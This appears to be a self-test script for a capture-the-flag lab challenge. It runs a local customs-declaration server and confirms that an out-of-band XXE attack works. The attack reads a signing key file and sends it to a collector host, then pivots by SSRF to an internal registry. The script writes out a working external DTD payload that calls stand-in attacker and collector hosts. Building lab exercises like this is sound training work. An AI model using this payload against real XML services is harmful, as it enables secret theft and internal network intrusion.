// Self-check for customs-clearance (M22) — out-of-band XXE (external DTD +
// collector) -> file exfil (k1) -> SSRF pivot to the internal Core registry (k2).
import assert from "node:assert/strict";
import { createCustomsServer } from "../app/server.js";

const FLAG = "RP{customs-clearance_k1_selftest}";
const events = [];
const srv = createCustomsServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const pubDtd = (dtd) => fetch(base + "/oob/dtd", { method: "PUT", body: dtd }).then((r) => r.json());
const declare = (xml) => fetch(base + "/declare", { method: "POST", headers: { "content-type": "application/xml" }, body: xml }).then((r) => r.json());
const log = () => fetch(base + "/oob/log").then((r) => r.json());

// Canonical OOB XXE external DTD: read a resource, smuggle it into a collector URL.
const evilDtd = (target) =>
  `<!ENTITY % file SYSTEM "${target}">\n` +
  `<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://collector.oob.internal/log?data=%file;'>">\n` +
  `%eval;\n%exfil;\n`;

const declareXml =
  `<?xml version="1.0"?>\n` +
  `<!DOCTYPE declaration [\n` +
  `  <!ENTITY % remote SYSTEM "http://attacker.oob.internal/evil.dtd">\n` +
  `  %remote;\n` +
  `]>\n<declaration><ref>BL-9931</ref></declaration>`;

try {
  assert.equal((await fetch(base + "/health")).status, 200);

  // The response never echoes parsed content: a benign declaration leaks nothing.
  const benign = await declare(`<?xml version="1.0"?><declaration><ref>BL-1</ref></declaration>`);
  assert.equal(benign.status, "received");
  assert.equal((await log()).entries.length, 0);
  assert.equal(events.length, 0);

  // --- k1: OOB XXE exfiltrates the customs signing key to the collector. ---
  await pubDtd(evilDtd("file:///srv/customs/secret.key"));
  const r1 = await declare(declareXml);
  assert.equal(r1.status, "received", "server stays blind (no in-band echo)");
  const entries = (await log()).entries;
  assert.ok(entries.length >= 1, "collector received an out-of-band hit");
  assert.equal(entries[entries.length - 1].data, FLAG, "the exfiltrated data is the customs key (k1 flag)");
  assert.equal(events.length, 0, "file read alone is not the Core pivot");

  // --- k2: point the same OOB mechanism at the internal Core registry (SSRF). ---
  await pubDtd(evilDtd("http://core-registry.internal/node"));
  const r2 = await declare(declareXml);
  assert.equal(r2.status, "received");
  assert.equal(events.length, 1, "reaching the internal Core registry emits impact");
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "ssrf_to_core_registry");
  assert.equal(events[0].evidence.via, "oob_xxe_external_dtd");

  // Impact emitted once.
  await declare(declareXml);
  assert.equal(events.length, 1, "impact emitted only once");

  console.log("[customs-clearance] self-test OK — OOB XXE exfil (flag) -> SSRF pivot to the internal Core registry (impact).");
} finally {
  srv.close();
}
